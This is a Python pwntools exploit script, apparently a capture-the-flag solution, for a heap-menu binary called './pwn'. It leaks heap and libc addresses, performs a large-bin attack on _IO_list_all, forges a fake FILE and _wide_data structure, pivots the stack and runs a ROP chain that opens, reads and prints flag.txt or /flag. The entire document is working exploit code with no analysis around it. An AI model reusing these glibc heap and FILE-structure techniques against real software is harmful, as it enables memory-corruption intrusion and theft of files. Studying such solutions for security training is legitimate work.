from pwn import *

context.arch = 'amd64'
context.log_level = 'debug'

def pwn():
    # p = process(['./ld.so', './pwn'], env={'LD_PRELOAD': './libc.so.6'})
    p = process('./pwn')
    libc = ELF("./libc.so.6", checksec=False)
    
    def op_malloc(idx, size): return p8(1) + p8(idx) + p16(size)
    def op_free(idx): return p8(2) + p8(idx)
    def op_show(idx): return p8(3) + p8(idx)
    def op_edit(idx, data): return p8(4) + p8(idx) + p16(len(data)) + flat(data)
    def op_exit(): return p8(5)
    def op_diag(): return p8(6)

    def get_leak(tube):
        while True:
            line = tube.recvline()
            if any(x in line for x in [b"Malloc Done", b"Del Done", b"Edit Done", b"Show Done", b"Pls input"]):
                continue
            return line.strip()

    # ==========================================
    # STEP 1 & 2: LEAK HEAP
    # ==========================================
    p.sendafter(b"Pls input the opcode\n", op_diag() + op_exit())
    p.recvuntil(b"diag:")
    
    pld = op_malloc(0, 0x418)
    pld += op_malloc(1, 0x418)
    pld += op_malloc(2, 0x418)
    pld += op_malloc(3, 0x418)
    pld += op_free(0)
    pld += op_free(2)
    pld += op_show(2) 
    pld += op_exit()
    p.sendafter(b"Pls input the opcode\n", pld)
    
    heap_leak_raw = get_leak(p)
    chunk_0_header = u64(heap_leak_raw.ljust(8, b'\x00')[:8])
    chunk_0_data = chunk_0_header + 0x10
    
    log.success(f"Chunk 0 Header: {hex(chunk_0_header)}")

    # ==========================================
    # STEP 3: LEAK LARGE BIN PTR & TÍNH LIBC BASE
    # ==========================================
    pld = op_malloc(4, 0x448) 
    pld += op_malloc(5, 0x418) 
    pld += op_malloc(6, 0x438) 
    pld += op_malloc(7, 0x418) 
    
    pld += op_free(4)
    pld += op_malloc(8, 0x458) 
    pld += op_show(4)          
    pld += op_free(6)          
    pld += op_exit()
    p.sendafter(b"Pls input the opcode\n", pld)

    large_bin_raw = get_leak(p)
    large_bin_ptr = u64(large_bin_raw.ljust(8, b'\x00')[:8])
    
    libc.address = large_bin_ptr - 0x21a0c0
    log.success(f"[*] LIBC BASE THỰC SỰ: {hex(libc.address)}")

    # ==========================================
    # STEP 4: CẤU TRÚC ÉP XUNG VÀ MICRO ROP
    # ==========================================
    magic_gadget = libc.address + 0x165fa0
    mov_rsp_rdx  = libc.address + 0x59fa0 

    # Payload0 chỉ dài 0x420 bytes (Siêu an toàn)
    payload0 = bytearray(b'\x00' * 0x420)
    def w0(offset, data): payload0[offset : offset+len(data)] = data

    # Fake IO Base
    w0(0x00, p64(0))                               
    w0(0x08, p64(chunk_0_data + 0x200))           
    w0(0x20, p64(0))                               
    w0(0x28, p64(1))                               
    w0(0x88, p64(chunk_0_data + 0x100))            
    w0(0xa0, p64(chunk_0_data + 0x100))         
    w0(0xc0, p64(1))                               
    w0(0xd8, p64(libc.sym['_IO_wfile_jumps']))     

    # _wide_data
    w0(0x118, p64(0))                              
    w0(0x120, p64(1))                              
    w0(0x1e0, p64(chunk_0_data + 0x100))
    w0(0x168, p64(magic_gadget))              

    # Vùng chứa String an toàn
    flag_txt = chunk_0_data + 0x150
    flag_root = chunk_0_data + 0x160
    bss_buf = libc.bss() + 0x800
    
    w0(0x150, b"flag.txt\x00")
    w0(0x160, b"/flag\x00")

    # Pivot Stack Tricks
    rop = ROP(libc)
    pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
    try: pop_2_regs = rop.find_gadget(['pop rsi', 'pop r15', 'ret'])[0]
    except: pop_2_regs = rop.find_gadget(['pop rbx', 'pop rbp', 'ret'])[0]

    w0(0x200, p64(pop_rdi))                        
    w0(0x208, p64(0))                              
    w0(0x210, p64(pop_2_regs))                     
    w0(0x218, p64(0))                              
    w0(0x220, p64(mov_rsp_rdx))                  

    # Rút các gadget cơ bản
    syscall_ret = rop.find_gadget(['syscall', 'ret'])[0]
    pop_rax = rop.find_gadget(['pop rax', 'ret'])[0]
    pop_rsi = rop.find_gadget(['pop rsi', 'ret'])[0]
    
    try:
        pop_rdx_r12 = rop.find_gadget(['pop rdx', 'pop r12', 'ret'])[0]
        def set_rdx(val): rop.raw(pop_rdx_r12); rop.raw(val); rop.raw(0) 
    except:
        pop_rdx = rop.find_gadget(['pop rdx', 'ret'])[0]
        def set_rdx(val): rop.raw(pop_rdx); rop.raw(val)

    # ------------------ MICRO ROP CHAIN ------------------
    AT_FDCWD = 0xffffffffffffff9c 

    # KHỐI 1: OPEN & OPENAT (Dùng chung RSI=0, RDX=0)
    rop.raw(pop_rsi); rop.raw(0)
    set_rdx(0)
    
    rop.raw(pop_rdi); rop.raw(flag_txt)
    rop.raw(pop_rax); rop.raw(2); rop.raw(syscall_ret) # open("flag.txt")
    
    rop.raw(pop_rdi); rop.raw(flag_root)
    rop.raw(pop_rax); rop.raw(2); rop.raw(syscall_ret) # open("/flag")

    rop.raw(pop_rdi); rop.raw(AT_FDCWD)
    rop.raw(pop_rsi); rop.raw(flag_txt)
    rop.raw(pop_rax); rop.raw(257); rop.raw(syscall_ret) # openat("flag.txt")

    # KHỐI 2: READ TỪ MỌI FD CÓ THỂ (Dùng chung RSI=bss_buf, RDX=0x100)
    rop.raw(pop_rsi); rop.raw(bss_buf)
    set_rdx(0x100)
    
    rop.raw(pop_rdi); rop.raw(3)
    rop.raw(pop_rax); rop.raw(0); rop.raw(syscall_ret) # read(3)
    
    rop.raw(pop_rdi); rop.raw(4)
    rop.raw(pop_rax); rop.raw(0); rop.raw(syscall_ret) # read(4)
    
    rop.raw(pop_rdi); rop.raw(5)
    rop.raw(pop_rax); rop.raw(0); rop.raw(syscall_ret) # read(5)

    # KHỐI 3: WRITE RA MÀN HÌNH (Dùng lại luôn RSI và RDX từ Khối 2)
    rop.raw(pop_rdi); rop.raw(1)
    rop.raw(pop_rax); rop.raw(1); rop.raw(syscall_ret) # write(1)

    # KHỐI 4: EXIT
    rop.raw(pop_rdi); rop.raw(0)
    rop.raw(pop_rax); rop.raw(60); rop.raw(syscall_ret)

    # Gắn ROP vào offset 0x228. ROP Chain này nhỏ gọn không bao giờ lo bị cắt!
    w0(0x228, rop.chain())

    # ==========================================
    # STEP 5: PIVOT _CHAIN & TRIGGER LBA
    # ==========================================
    payloadC = bytearray(b'\x00' * 0x60)
    payloadC[0x68 - 0x10 : 0x68 - 0x10 + 8] = p64(chunk_0_data)

    chunk_A_header = chunk_0_header + 0x1080
    target = libc.sym['_IO_list_all'] - 0x20
    
    payloadA = p64(large_bin_ptr) + p64(large_bin_ptr) + p64(chunk_A_header) + p64(target)

    # Tổng Payload gửi qua server lúc này nhỏ gọn mức 1204 bytes (< 1280)
    pld = op_edit(0, bytes(payload0))
    pld += op_edit(4, payloadA)
    pld += op_malloc(9, 0x458)
    pld += op_edit(6, bytes(payloadC))
    
    # 💥 BÙM! 
    pld += op_free(1)
    pld += op_free(1) 
    
    p.sendafter(b"Pls input the opcode\n", pld)
    p.interactive()

if __name__ == "__main__":
    pwn()